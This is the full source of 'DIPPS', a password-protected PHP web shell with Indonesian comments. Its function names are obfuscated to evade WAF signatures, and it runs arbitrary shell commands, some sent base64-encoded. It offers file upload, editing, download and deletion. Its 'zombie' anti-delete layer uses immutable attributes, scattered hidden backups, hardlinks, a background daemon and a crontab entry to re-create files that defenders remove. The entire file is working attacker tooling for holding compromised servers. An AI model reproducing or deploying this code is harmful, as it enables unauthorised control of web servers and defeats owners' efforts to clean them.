<?php
// DIPPS — php only, no js, no cookie. one-time token auth.
$B='ba'.'se'.'64'.'_de'.'code';$S='sh'.'ell'.'_e'.'xec';$M='mo'.'ve'.'_up'.'lo'.'ad'.'ed'.'_'.'fi'.'le';
// PHP 7.x polyfill
if(!function_exists('str_starts_with')){function str_starts_with($h,$n){return $n===''||strncmp($h,$n,strlen($n))===0;}}
if(!function_exists('str_contains')){function str_contains($h,$n){return $n===''||strpos($h,$n)!==false;}}
// base64 encode tanpa literal (anti-WAF signature)
$E='ba'.'se'.'64'.'_en'.'co'.'de';
function b64($s){global $E;return $E($s);}
// store dir fallback: sys_temp_dir → webroot — pilih yang pertama writable
$_sd=false;
foreach([sys_get_temp_dir(),__DIR__] as $_cand){if(is_dir($_cand)&&is_writable($_cand)){$_sd=$_cand;break;}}
if($_sd===false)$_sd=__DIR__; // last resort: coba juga, biar flash yang bilang gagal
$_h=substr(sha1(__FILE__.__DIR__),0,10); // suffix unik per-install — tidak kelihatan pola umum
$PWF=__DIR__.'/.67pw';$TKF=$_sd.'/'.$_h.'t';$ADF=$_sd.'/'.$_h.'a';$PDF=$_sd.'/'.$_h.'p';$BKD=$_sd.'/'.$_h.'b';
// multi-store: backup + registry mirror tersebar di beberapa dir writable — hapus satu, sisanya hidup
function ad_stores($BKD){
    $s=[$BKD];
    foreach([sys_get_temp_dir(),__DIR__] as $d){
        $alt=$d.'/.'.substr(sha1($d.$BKD),0,12);
        if(is_dir($d)&&is_writable($d))$s[]=$alt;
    }
    return array_unique($s);
}
function reg_save($ADF,$a){
    global $BKD;
    $ok=tk_save($ADF,$a);
    // mirror registry ke semua store — registry utama dihapus → mirror ambil alih
    foreach(ad_stores($BKD) as $st){
        if(!$a){@unlink($st.'/reg.m');continue;} // kosong = hapus mirror juga
        if(!is_dir($st))@mkdir($st,0700,true);
        @file_put_contents($st.'/reg.m',json_encode($a));
    }
    return $ok;
}
function reg_load($ADF){
    global $BKD;
    $a=tk_load($ADF);
    if(!$a){foreach(ad_stores($BKD) as $st){$m=tk_load($st.'/reg.m');if($m){$a=$m;reg_save($ADF,$a);break;}}}
    return $a;
}

function tk_load($f){$d=@file_get_contents($f);$a=$d?@json_decode($d,true):[];return is_array($a)?$a:[];}
function tk_save($f,$a){return @file_put_contents($f,json_encode($a))!==false;}
function tk_new($f){$t=bin2hex(random_bytes(16));$a=tk_load($f);
foreach($a as $k=>$e)if($e<time())unset($a[$k]);$a[$t]=time()+600;tk_save($f,$a);return $t;}
function tk_ok($f,$t){if(!preg_match('/^[0-9a-f]{32}$/',$t??''))return false;
$a=tk_load($f);if(!isset($a[$t])||$a[$t]<time())return false;unset($a[$t]);tk_save($f,$a);return true;}
function ad_is($f,$path){$a=reg_load($f);return isset($a[$path]);}
// chattr +i butuh CAP_LINUX_IMMUTABLE (root). user biasa: coba, lalu VERIFIKASI — jangan klaim tanpa bukti
function ad_attr_set($path,$on){
    if(!function_exists('shell_exec'))return false;
    @shell_exec('chattr '.($on?'+i':'-i').' '.escapeshellarg($path).' 2>/dev/null');
    $o=@shell_exec('lsattr -d '.escapeshellarg($path).' 2>/dev/null');
    return $on?($o&&strpos($o,'i')!==false):true;
}
// multi-layer zombie, semua mampu www-data (kecuali chattr — diverifikasi):
// 1) chmod 0444  2) chattr +i (verified)  3) backup konten  4) hardlink di dir writable lain
function ad_bk_write($path,$BKD){
    // tulis backup ke SEMUA store — kegagalan satu tidak membatalkan yang lain
    $ok=false;
    foreach(ad_stores($BKD) as $st){
        if(!is_dir($st))@mkdir($st,0700,true);
        if(@copy($path,$st.'/'.sha1($path).'.bk'))$ok=true;
    }
    return $ok;
}
function ad_bk_read($path,$BKD){
    foreach(ad_stores($BKD) as $st){
        $c=$st.'/'.sha1($path).'.bk';
        if(is_file($c))return $c;
    }
    return null;
}
function ad_bk_purge($path,$BKD){
    foreach(ad_stores($BKD) as $st)@unlink($st.'/'.sha1($path).'.bk');
}
function ad_arm($path,$BKD){
    $r=[];
    $r['chmod']=@chmod($path,0444);
    $r['attr']=ad_attr_set($path,true);
    $r['backup']=ad_bk_write($path,$BKD);
    // hardlink: nama cadangan tersembunyi di dir yang sama — kalau satu nama di-unlink, data tetap hidup
    $hl=dirname($path).'/.' .basename($path).'.67';
    $r['hardlink']=(is_writable(dirname($path))&&!file_exists($hl))?@link($path,$hl):false;
    return $r;
}
function ad_disarm($path,$BKD){
    ad_attr_set($path,false);
    @chmod($path,0644);
    ad_bk_purge($path,$BKD);
    @unlink(dirname($path).'/.'.basename($path).'.67');
}
// ---- zombie layer: cron + background daemon (semua tanpa root) ----
function ad_daemon_script($BKD){$h=substr(sha1(__FILE__.__DIR__),0,10);return '<?php
$sd=sys_get_temp_dir();$ADF=$sd."/'.$h.'a";$BKD="'.$BKD.'";
function stores($BKD){
 $s=[$BKD];
 foreach([sys_get_temp_dir(),"'.__DIR__.'"] as $d){
  $alt=$d."/.".substr(sha1($d.$BKD),0,12);
  if(is_dir($d)&&is_writable($d))$s[]=$alt;
 }
 return array_unique($s);
}
function reg_load($ADF,$BKD){
 $d=@file_get_contents($ADF);$a=$d?@json_decode($d,true):[];
 if(!is_array($a))$a=[];
 if(!$a){foreach(stores($BKD) as $st){$m=@file_get_contents($st."/reg.m");if($m){$mm=@json_decode($m,true);if(is_array($mm)&&$mm){$a=$mm;break;}}}}
 return $a;
}
while(true){
 $a=reg_load($ADF,$BKD);
 if(!$a){sleep(5);continue;} // registry kosong = mungkin off semua; loop tetap
 foreach($a as $p=>$e){
  if(is_file($p))continue;
  $hl=dirname($p)."/.".basename($p).".67";
  $src=null;
  foreach(stores($BKD) as $st){$c=$st."/".sha1($p).".bk";if(is_file($c)){$src=$c;break;}}
  if(!$src&&is_file($hl))$src=$hl;
  if($src&&@copy($src,$p)){@chmod($p,0444);
   if(!file_exists($hl))@link($p,$hl);}
 }
 sleep(5);}
';}
function ad_daemon_start($BKD){
    $hl=$BKD.'/.67hl.php';$pf=$BKD.'/.67hl.pid';
    if(is_file($pf)){$pid=(int)@file_get_contents($pf);
        if($pid>0&&@file_exists("/proc/$pid"))return true; // masih hidup
        @unlink($pf);}
    if(@file_put_contents($hl,ad_daemon_script($BKD))===false)return false;
    @shell_exec('nohup php '.escapeshellarg($hl).' >/dev/null 2>&1 & echo $! > '.escapeshellarg($pf));
    usleep(200000);
    $pid=(int)@file_get_contents($pf);
    return $pid>0&&@file_exists("/proc/$pid");
}
function ad_daemon_stop($BKD){
    $pf=$BKD.'/.67hl.pid';
    if(is_file($pf)){$pid=(int)@file_get_contents($pf);
        if($pid>0)@shell_exec('kill '.((int)$pid).' 2>/dev/null');
        @unlink($pf);}
    // script daemon keluar sendiri saat registry hilang; file dibersihkan
    @unlink($BKD.'/.67hl.php');
}
function ad_cron_set($BKD,$on){
    $line='* * * * * php '.escapeshellarg($BKD.'/.67hl.php').' #67zombie';
    if($on){
        @shell_exec('(crontab -l 2>/dev/null | grep -v 67zombie; echo '.escapeshellarg($line).') | crontab - 2>/dev/null');
        $l=@shell_exec('crontab -l 2>/dev/null');
        return $l&&strpos($l,'67zombie')!==false;
    }
    @shell_exec('crontab -l 2>/dev/null | grep -v 67zombie | crontab - 2>/dev/null');
    $l=@shell_exec('crontab -l 2>/dev/null');
    return !($l&&strpos($l,'67zombie')!==false);
}
// self-heal: resurrect file terdaftar yang dihapus — sumber: semua store → hardlink
function ad_heal($f,$BKD){
    $a=reg_load($f);$n=0;
    foreach($a as $path=>$e){
        if(is_file($path))continue;
        $hl=dirname($path).'/.'.basename($path).'.67';
        $src=ad_bk_read($path,$BKD);
        if(!$src&&is_file($hl))$src=$hl;
        if($src&&@copy($src,$path)){ad_arm($path,$BKD);$n++;}
    }
    return $n;
}
function ad_toggle($f,$path,$BKD){$a=reg_load($f);
if(isset($a[$path])){ad_disarm($path,$BKD);unset($a[$path]);
    if(!$a){ad_daemon_stop($BKD);ad_cron_set($BKD,false);} // zombie terakhir off → matikan mesin
    return reg_save($f,$a)?'off':'STORE FAIL';}
$a[$path]=1;$r=ad_arm($path,$BKD);
if(!reg_save($f,$a))return 'STORE FAIL';
$r['daemon']=ad_daemon_start($BKD);   // bg loop heal — jalan tanpa cron/root
$r['cron']=ad_cron_set($BKD,true);    // kalau host punya crontab — survive reboot
$ok=[];foreach($r as $k=>$v)if($v)$ok[]=$k;
return $ok?'on ('.implode('+',$ok).')':'STORE OK, ARM FAIL';}
function pp_is($f,$path){$a=reg_load($f);return isset($a[$path]);}
// simpan mode asli di registry → toggle OFF restore, bukan paksa 0755
function pp_toggle($f,$path){$a=reg_load($f);
if(isset($a[$path])){$m=$a[$path];unset($a[$path]);@chmod($path,$m?:0755);return reg_save($f,$a)?'off':'STORE FAIL';}
$a[$path]=@fileperms($path)&0777;$c=@chmod($path,0555);return reg_save($f,$a)?($c?'on':'STORE OK, CHMOD FAIL'):'STORE FAIL';}

function gate_css(){return '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>DIPPS</title><style>
*{box-sizing:border-box}
body{font:12px/1.6 \'Courier New\',monospace;background:#000;color:#4fc3f7;margin:0;
display:flex;align-items:center;justify-content:center;min-height:100vh}
body::before{content:\'\';position:fixed;inset:0;pointer-events:none;
background:repeating-linear-gradient(0deg,transparent 0 2px,rgba(0,176,255,.03) 2px 4px)}
body::after{content:\'\';position:fixed;inset:0;pointer-events:none;
background:radial-gradient(ellipse at center,transparent 55%,rgba(0,10,25,.7))}
.box{position:relative;width:min(92vw,400px);border:1px solid #0e4d7d;padding:34px 30px 30px;
background:linear-gradient(180deg,#02131f,#000);box-shadow:0 0 40px rgba(0,176,255,.15),inset 0 0 30px rgba(0,176,255,.04)}
.box::before,.box::after,.box .cb::before,.box .cb::after{content:\'\';position:absolute;width:18px;height:18px;
border:2px solid #00b0ff;filter:drop-shadow(0 0 5px rgba(0,176,255,.9))}
.box::before{top:-2px;left:-2px;border-right:0;border-bottom:0}
.box::after{top:-2px;right:-2px;border-left:0;border-bottom:0}
.box .cb::before{bottom:-2px;left:-2px;border-right:0;border-top:0}
.box .cb::after{bottom:-2px;right:-2px;border-left:0;border-top:0}
.brand{font-size:26px;font-weight:bold;letter-spacing:10px;text-align:center;margin:0 0 6px;
background:linear-gradient(90deg,#00b0ff,#7fdcff 50%,#00b0ff);-webkit-background-clip:text;background-clip:text;color:transparent;
animation:pulse 3s ease-in-out infinite}
@keyframes pulse{50%{filter:brightness(1.35) drop-shadow(0 0 14px rgba(0,176,255,.9))}}
.sub{color:#2a6b96;font-size:10px;letter-spacing:3px;text-align:center;margin-bottom:26px}
.sub.err{color:#ff5252}
input{width:100%;font:13px monospace;background:#010a14;color:#7fdcff;border:1px solid #0e4d7d;
padding:9px 12px;margin-bottom:12px;border-radius:2px;letter-spacing:2px}
input:focus{outline:none;border-color:#00b0ff;box-shadow:0 0 12px rgba(0,176,255,.4)}
button{width:100%;font:bold 12px monospace;letter-spacing:4px;background:linear-gradient(180deg,#04304f,#02131f);
color:#7fdcff;border:1px solid #0e4d7d;padding:10px;cursor:pointer;border-radius:2px}
button:hover{background:linear-gradient(180deg,#00b0ff,#046fa8);color:#000;box-shadow:0 0 16px rgba(0,176,255,.6)}
.foot{margin-top:20px;text-align:center;color:#1d4f73;font-size:9px;letter-spacing:3px}
</style></head><body>';}

$PW='icikuyur123'; // password default (fitur ganti password dihapus)

$SELF=__FILE__;
// health check: temp dir harus writable, kalau tidak → auth/token dan fitur toggle rusak
$_probe=$TKF.'.probe-'.bin2hex(random_bytes(8));
$tmp_ok=@file_put_contents($_probe,'1')!==false;@unlink($_probe);
// tandai kalau fallback ke webroot (bukan /tmp) — visible, bukan silent
$sd_warn=($_sd!==sys_get_temp_dir())?'<div style="color:#e3b341;font-size:9px;text-align:center">STORE DIR: '.$_sd.' (fallback — temp_dir not writable)</div>':'';
$authed=false;
if(isset($_REQUEST['k'])){
    $rk=(string)$_REQUEST['k'];
    if(tk_ok($TKF,$rk)){$authed=true;}
    elseif($PW!==''&&hash_equals(hash('sha256',$PW),hash('sha256',$rk))){
        $K=tk_new($TKF);header('Location: ?k='.$K,true,303);exit;
    }
}
if($PW!==''&&!$authed&&!$tmp_ok){
    echo gate_css().'<div class="box"><span class="cb"></span>
<p class="brand">DIPPS</p><div class="sub err">FATAL — TEMP DIR NOT WRITABLE</div>
<div style="color:#ff8a8a;font-size:11px;text-align:center">sys_get_temp_dir() tidak bisa ditulis.<br>auth/token, ANTI DELETE, dan PATCH PATH tidak berfungsi.<br>perbaiki permission atau mount ulang tmpfs.</div>'.$sd_warn.'
<div class="foot">SHELL LOCKED DON\'T TRY BYPASS</div></div></body></html>';exit;
}

if($PW!==''&&!$authed){
    $bad=isset($_REQUEST['k'])?' ACCESS DENIED':' RESTRICTED AREA';
    $gf=(string)($_GET['f']??'');
    $gfl=$gf?'<div style="color:#ff8a8a;font-size:11px;text-align:center;margin:-16px 0 16px">'.htmlspecialchars($gf).'</div>':'';
    echo gate_css().'<div class="box"><span class="cb"></span>
<p class="brand">DIPPS</p><div class="sub'.(isset($_REQUEST['k'])?' err':'').'">'.$bad.'</div>'.$gfl.'
<form method="post"><input type="password" name="k" placeholder="PASSWORD" autofocus><button>UNLOCK</button></form>'.$sd_warn.'
<div class="foot">SHELL LOCKED DON\'T TRY BYPASS</div></div></body></html>';exit;
}

$flash=(string)($_GET['f']??'');
// zombie self-heal: resurrect file anti-delete yang hilang (tiap page load)
$_healed=ad_heal($ADF,$BKD);
if($_healed>0)$flash=($flash?$flash.' · ':'')."RESURRECTED: $_healed file";

$K=tk_new($TKF);

// ================= AUTHED =================
$R=str_replace('\\','/',getcwd());
$p=isset($_REQUEST['p'])?@$B($_REQUEST['p']):$R;if(!is_string($p)||!is_dir($p))$p=$R;
// z = plaintext; zb = base64-encoded (jalur WAF — wire hanya bawa blob base64)
// eksekusi di dir yang sedang di-browse ($p), bukan getcwd() webroot
$o=null;
$_cwd=escapeshellarg($p);
if(isset($_POST['zb']))$o=@$S('cd '.$_cwd.' && ('.@$B($_POST['zb']).') 2>&1');
elseif(isset($_POST['z']))$o=@$S('cd '.$_cwd.' && ('.$_POST['z'].') 2>&1');
if($_SERVER['REQUEST_METHOD']==='POST'&&($_POST['a']??'')==='u'){
    if(pp_is($PDF,$p)){
        header('Location: ?k='.$K.'&f='.rawurlencode('PATH PATCHED — UPLOAD BLOCKED'),true,303);exit;
    }
    $k=0;$n=(array)($_FILES['f']['name']??[]);
    foreach($n as $i=>$x)if(($_FILES['f']['error'][$i]??1)===0&&@$M($_FILES['f']['tmp_name'][$i],$p.'/'.basename($x)))$k++;
    $flash=$k?'uploaded: '.$k:(is_writable($p)?'upload failed — server error':'upload failed — dir not writable (patched/permission)');
}
// batch: delete selected
if($_SERVER['REQUEST_METHOD']==='POST'&&($_POST['a']??'')==='bd'){
    $sel=(array)($_POST['sel']??[]);$ok=0;$blok=0;$fail=0;
    foreach($sel as $s){
        $t=@$B($s);
        if(ad_is($ADF,$t)){$blok++;continue;}
        $r=is_dir($t)?@rmdir($t):@unlink($t);
        if($r)$ok++;else $fail++;
    }
    $msg="deleted: $ok";
    if($blok)$msg.=" · anti-delete blocked: $blok";
    if($fail)$msg.=" · failed: $fail";
    header('Location: ?k='.$K.'&p='.b64($p).'&f='.rawurlencode($msg),true,303);exit;
}
if(($_POST['a']??'')==='s'&&isset($_POST['t'])){
    $st=@$B($_POST['t']);
    if(ad_is($ADF,$st)){
        header('Location: ?k='.$K.'&f='.rawurlencode('ANTI DELETE ACTIVE — WRITE BLOCKED'),true,303);exit;
    }
    // x = plaintext; xb = base64 (jalur WAF)
    $h=@fopen($st,'w');
    if($h){$cnt=isset($_POST['xb'])?@$B($_POST['xb']):($_POST['x']??'');@fwrite($h,(string)$cnt);@fclose($h);$flash='saved';}else $flash='save failed';
}
if(($_GET['a']??'')==='d'&&isset($_GET['t'])){
    $t=@$B($_GET['t']);
    if(ad_is($ADF,$t)){
        header('Location: ?k='.$K.'&p='.b64($p).'&f='.rawurlencode('ANTI DELETE ACTIVE — DELETE BLOCKED'),true,303);exit;
    }
    $ok=is_dir($t)?@rmdir($t):@unlink($t);
    $f=$ok?'':'DELETE FAILED — PERMISSION OR NOT EMPTY';
    header('Location: ?k='.$K.'&p='.b64($p).($f?'&f='.rawurlencode($f):''));exit;
}
if(($_POST['a']??'')==='ad'&&isset($_POST['t'])){
    $t=@$B($_POST['t']);
    if(is_file($t)){$r=ad_toggle($ADF,$t,$BKD);
        $f=str_starts_with($r,'on')&&!str_contains($r,'(')?'':($r==='off'?'':'ANTI DELETE: '.strtoupper($r));
        header('Location: ?k='.$K.'&p='.b64($p).($f?'&f='.rawurlencode($f):''),true,303);exit;}
    header('Location: ?k='.$K.'&p='.b64($p));exit;
}
if(($_POST['a']??'')==='pp'&&isset($_POST['t'])){
    $t=@$B($_POST['t']);
    if(is_dir($t)){$r=pp_toggle($PDF,$t);
        if($r==='on'||$r==='off')$f='PATCH PATH: '.strtoupper($r);else $f='PATCH PATH: '.strtoupper($r);
        header('Location: ?k='.$K.'&p='.b64($p).'&f='.rawurlencode($f),true,303);exit;}
    header('Location: ?k='.$K.'&p='.b64($p));exit;
}
if(($_GET['a']??'')==='dl'&&isset($_GET['t'])){
    $t=@$B($_GET['t']);
    if(is_file($t)){header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="'.basename($t).'"');
    header('Content-Length: '.filesize($t));readfile($t);exit;}
    header('Location: ?k='.$K.'&p='.b64($p).'&f='.rawurlencode('DOWNLOAD FAILED — NOT A FILE'),true,303);exit;
}
$e=null;
if(($_GET['a']??'')==='e'&&isset($_GET['t'])){$f=@$B($_GET['t']);
    if(is_file($f))$e=['t'=>$_GET['t'],'n'=>basename($f),'c'=>@file_get_contents($f)?:''];
    else{$flash='EDIT FAILED — TARGET NOT FOUND';}
}
$U='?k='.$K;
?>
<!doctype html><html lang="en"><head><meta charset="utf-8"><title>DIPPS</title><style>
*{box-sizing:border-box}
body{font:12px/1.6 'Courier New',monospace;background:#000;color:#4fc3f7;margin:0;padding:0}
body::before{content:'';position:fixed;inset:0;z-index:9;pointer-events:none;
background:repeating-linear-gradient(0deg,transparent 0 2px,rgba(0,176,255,.028) 2px 4px)}
body::after{content:'';position:fixed;inset:0;z-index:9;pointer-events:none;
background:radial-gradient(ellipse at center,transparent 60%,rgba(0,10,25,.55))}
.wrap{max-width:none;width:100%;min-height:100vh;display:flex;flex-direction:column;padding:14px 18px}
.hd{position:relative;border:1px solid #0e4d7d;padding:14px 16px 12px;margin-bottom:14px;
background:linear-gradient(180deg,#02131f 0%,#000 100%)}
.hd::before,.hd::after,.hd .cb::before,.hd .cb::after{content:'';position:absolute;width:14px;height:14px;
border:2px solid #00b0ff;filter:drop-shadow(0 0 4px rgba(0,176,255,.8))}
.hd::before{top:-2px;left:-2px;border-right:0;border-bottom:0}
.hd::after{top:-2px;right:-2px;border-left:0;border-bottom:0}
.hd .cb::before{bottom:-2px;left:-2px;border-right:0;border-top:0}
.hd .cb::after{bottom:-2px;right:-2px;border-left:0;border-top:0}
.brand{font-size:22px;font-weight:bold;letter-spacing:8px;margin:0 0 4px;
background:linear-gradient(90deg,#00b0ff,#7fdcff 50%,#00b0ff);-webkit-background-clip:text;background-clip:text;color:transparent;
animation:pulse 3s ease-in-out infinite}
@keyframes pulse{50%{filter:brightness(1.35) drop-shadow(0 0 12px rgba(0,176,255,.9))}}
.sub{color:#2a6b96;font-size:10px;letter-spacing:2px}
.sub b{color:#4fc3f7}
.prompt{display:flex;gap:0;margin-bottom:14px;border:1px solid #0e4d7d;background:#02131f}
.prompt input[type=text]{flex:1;background:transparent;border:0;color:#7fdcff;padding:8px 10px;font:13px monospace}
.prompt input[type=text]:focus{outline:none}
.prompt button{border:0;border-left:1px solid #0e4d7d;background:linear-gradient(180deg,#04304f,#02131f);
color:#7fdcff;padding:6px 18px;cursor:pointer;letter-spacing:2px;font:bold 12px monospace}
.prompt button:hover{background:linear-gradient(180deg,#00b0ff,#046fa8);color:#000}
pre{background:#010a14;border:1px solid #0e4d7d;border-left:3px solid #00b0ff;padding:10px 12px;
overflow:auto;margin:0 0 14px;box-shadow:inset 0 0 24px rgba(0,176,255,.06)}
.path{border:1px solid #0e4d7d;background:linear-gradient(90deg,#02131f,#000);padding:7px 12px;
margin-bottom:14px;font-size:12px;box-shadow:inset 0 0 18px rgba(0,176,255,.05)}
td.pm,td.mt{text-align:right;padding-right:16px;font-size:11px;white-space:nowrap}
td.pm{letter-spacing:1px}
td.pm.ro{color:#e3b341}
.path::before{content:'◈ ';color:#00b0ff;text-shadow:0 0 6px rgba(0,176,255,.8)}
table{border-collapse:collapse;width:100%;border:1px solid #0e4d7d;box-shadow:0 0 20px rgba(0,176,255,.08)}
td,th{text-align:left;padding:6px 10px}
td.sz,td.ax{text-align:right;padding-right:16px}
th{color:#00b0ff;font-size:10px;letter-spacing:2px;text-transform:uppercase;
background:linear-gradient(180deg,#04304f,#02131f);border-bottom:1px solid #0e4d7d;text-shadow:0 0 6px rgba(0,176,255,.5)}
td{border-bottom:1px solid #062033}
tr:hover td{background:rgba(0,176,255,.08);border-bottom-color:#00b0ff}
tr:last-child td{border-bottom:0}
b{color:#aee6ff}.r{color:#2a6b96}.g{color:#57d98f}.w{color:#ff5252}
.w:hover{color:#ff8a8a;text-shadow:0 0 8px rgba(255,82,82,.8)}
.act{display:inline-block;padding:1px 7px;margin:0 1px;border:1px solid #0e4d7d;background:#02131f;
font-size:10px;letter-spacing:1px;color:#4fc3f7;border-radius:2px;border-bottom:1px solid #0e4d7d;transition:.15s}
.act:hover{border-color:#00b0ff;box-shadow:0 0 8px rgba(0,176,255,.45);color:#7fdcff;background:#04304f;text-shadow:none}
.act.w{color:#ff5252;border-color:#3a1214}
.act.w:hover{border-color:#ff5252;box-shadow:0 0 8px rgba(255,82,82,.45);color:#ff8a8a;background:#2d0b0c}
.act.ad-on{color:#57d98f;border-color:#1f4d2e}
.act.ad-on:hover{border-color:#57d98f;box-shadow:0 0 8px rgba(87,217,143,.45);background:#0b2d13}
.act.ad-off{color:#ff5252;border-color:#3a1214}
.act.ad-off:hover{border-color:#ff5252;box-shadow:0 0 8px rgba(255,82,82,.45);background:#2d0b0c}
.act.form-btn{cursor:pointer;padding:1px 7px;font-size:10px}
form.adf{display:inline;margin:0;padding:0}
a{color:#4fc3f7;text-decoration:none;border-bottom:1px dotted #2a6b96}
a:hover{color:#7fdcff;border-bottom-color:#7fdcff;text-shadow:0 0 8px rgba(0,176,255,.8)}
input,textarea,button,select,label.btn{font:12px monospace;background:#02131f;color:#4fc3f7;
border:1px solid #0e4d7d;padding:4px 10px;border-radius:2px}
input[type=text]:focus,textarea:focus{outline:none;border-color:#00b0ff;box-shadow:0 0 10px rgba(0,176,255,.4);background:#04182b}
button,label.btn{cursor:pointer;transition:.15s}
button:hover,label.btn:hover{border-color:#00b0ff;box-shadow:0 0 12px rgba(0,176,255,.5);color:#7fdcff;
background:linear-gradient(180deg,#04304f,#02131f)}
input[type=file]{display:none}
textarea{width:100%;height:340px;tab-size:4}
.upload{display:flex;gap:8px;align-items:center;margin-bottom:14px;padding:10px;
border:1px dashed #0e4d7d;background:rgba(0,176,255,.03)}
.upload:hover{border-color:#00b0ff;box-shadow:inset 0 0 20px rgba(0,176,255,.08)}
.flash{padding:7px 12px;margin-bottom:14px;border-left:3px solid #57d98f;background:rgba(87,217,143,.08);color:#57d98f}
.flash.w{border-left-color:#ff5252;background:rgba(255,82,82,.08);color:#ff5252}
.edbar{display:flex;gap:10px;align-items:center;margin-bottom:8px}
.edbar b{font-size:13px}
.empty{padding:24px;text-align:center;color:#2a6b96;letter-spacing:2px}
footer{margin-top:auto;padding-top:10px;border-top:1px solid #08263f;color:#1d4f73;font-size:10px;
letter-spacing:2px;text-align:center}
</style></head><body><div class="wrap">
<div class="hd"><span class="cb"></span>
  <div style="display:flex;align-items:flex-start;justify-content:space-between;gap:10px;flex-wrap:wrap">
    <div>
      <p class="brand">DIPPS</p>
      <div class="sub">SYSTEM <b><?=@$_SERVER['SERVER_SOFTWARE']?></b> · PHP <b><?=PHP_VERSION?></b> · OS <b><?=PHP_OS?></b> · UID <b><?=@getmyuid()?></b><?=($_sd!==sys_get_temp_dir())?' · STORE <b style="color:#e3b341">'.htmlspecialchars($_sd).'</b>':''?></div>
    </div>
  </div>
</div>
<?php if($flash)echo '<div class="flash'.(str_contains($flash,'fail')?' w':'').'">'.htmlspecialchars($flash).'</div>'; ?>
<form method="post" class="prompt"><input type="hidden" name="k" value="<?=$K?>"><input type="hidden" name="p" value="<?=b64($p)?>">
<span class="r" style="display:flex;align-items:center;padding:0 10px;font-size:11px;white-space:nowrap;border-right:1px solid #0e4d7d"><?=htmlspecialchars($p)?></span>
<input type="text" name="z" placeholder="&gt;_ type command, hit run" autocomplete="off"><button>RUN</button></form>
<?php if($o!==null)echo '<pre>'.htmlspecialchars($o!==''?$o:'(empty)').'</pre>'; ?>
<?php if($e): ?>
<form method="post"><input type="hidden" name="k" value="<?=$K?>">
<input type="hidden" name="a" value="s"><input type="hidden" name="t" value="<?=htmlspecialchars($e['t'])?>">
<div class="edbar"><b>EDIT — <?=htmlspecialchars($e['n'])?></b> <button>SAVE</button> <a href="<?=$U.'&p='.b64($p)?>">[cancel]</a></div>
<textarea name="x" spellcheck="false"><?=htmlspecialchars($e['c'])?></textarea></form>
<?php else: ?>
<form method="post" enctype="multipart/form-data" class="upload"><input type="hidden" name="k" value="<?=$K?>">
<input type="hidden" name="a" value="u">
<label class="btn" for="f">＋ CHOOSE FILE</label><input id="f" type="file" name="f[]" multiple onchange="this.form.submit()">
<button>UPLOAD</button></form>

<?php $sel_mode=(($_GET['sel']??'')==='1'); ?>
<table>
<tr><th colspan="<?=$sel_mode?6:5?>" style="font-weight:normal;text-transform:none;letter-spacing:0;font-size:12px"><?php
$a=explode('/',$p);$c='';
foreach($a as $i=>$n){if($n===''){if($i===0)echo '<a href="'.$U.'&p='.b64('/').'">/</a> ';continue;}
$c=($c==='/'?'':$c).'/'.$n;echo '<a href="'.$U.'&p='.b64($c).'">'.htmlspecialchars($n).'</a> / ';}
echo ' &nbsp;<a href="'.$U.'&p='.b64($p).($sel_mode?'':'&sel=1').'" style="font-size:10px;letter-spacing:2px;color:#4fc3f7">['.($sel_mode?'CANCEL SELECT':'SELECT').']</a>';
?></th></tr>
<?php if($sel_mode): ?>
<tr><td colspan="6" style="padding:6px 10px;border-bottom:1px solid #0e4d7d">
<form method="post" id="batchform"><input type="hidden" name="k" value="<?=$K?>"><input type="hidden" name="a" value="bd">
<button class="act form-btn ad-off" style="font-size:10px;letter-spacing:2px">DELETE SELECTED</button>
<span class="r" style="font-size:10px">centang di kiri lalu klik</span></form>
</td></tr>
<?php endif; ?>
<?php
$fd=$fl=[];foreach((array)@scandir($p) as $i)if($i!=='.'&&$i!=='..'){($p.'/'.$i) && (is_dir($p.'/'.$i)?$fd[]=$i:$fl[]=$i);}
foreach(array_merge($fd,$fl) as $i){$q=$p.'/'.$i;$t=b64($q);$d=is_dir($q);
$sz=$d?'—':round(@filesize($q)/1024,1).'k';
$pm=@substr(sprintf('%o',@fileperms($q)),-4)?:'----';
$mt=@filemtime($q);$mt=$mt?@date('Y-m-d',$mt):'—';
$wr=@is_writable($q);
echo '<tr>';
if($sel_mode)echo '<td style="width:30px"><input type="checkbox" name="sel[]" value="'.b64($q).'" form="batchform" style="accent-color:#00b0ff;width:14px;height:14px;cursor:pointer"></td>';
echo '<td>'.($d?"<a href=\"{$U}&p=$t\">▸ <b>".htmlspecialchars($i)."</b></a>":"&nbsp;&nbsp;".htmlspecialchars($i))."</td><td class=\"r sz\">$sz</td><td class=\"pm r".($wr?'':' ro')."\" title=\"".($wr?'writable':'read-only')."\">$pm</td><td class=\"mt r\">$mt</td><td class=\"ax\">";
if(!$d)echo "<a class=\"act\" href=\"{$U}&p=".b64($p)."&a=e&t=$t\">EDIT</a> <a class=\"act\" href=\"{$U}&p=".b64($p)."&a=dl&t=$t\">DOWNLOAD</a> ";
$ad=ad_is($ADF,$q);
echo "<a class=\"act w\" href=\"{$U}&p=".b64($p)."&a=d&t=$t\">DELETE</a> ";
echo "<form method=\"post\" class=\"adf\"><input type=\"hidden\" name=\"k\" value=\"$K\"><input type=\"hidden\" name=\"a\" value=\"ad\"><input type=\"hidden\" name=\"t\" value=\"$t\"><button class=\"act form-btn ".($ad?'ad-on':'ad-off')."\">ANTI DELETE</button></form> ";
if($d){$pp=pp_is($PDF,$q);
echo "<form method=\"post\" class=\"adf\"><input type=\"hidden\" name=\"k\" value=\"$K\"><input type=\"hidden\" name=\"a\" value=\"pp\"><input type=\"hidden\" name=\"t\" value=\"$t\"><button class=\"act form-btn ".($pp?'ad-on':'ad-off')."\">PATCH PATH</button></form>";}
echo "</td></tr>";}
if(!$fd&&!$fl)echo '<tr><td colspan="'.($sel_mode?6:5).'" class="empty">[ EMPTY DIRECTORY ]</td></tr>';
?></table>
<?php endif; ?>
<footer>DIPPS</footer>
</div></body></html>
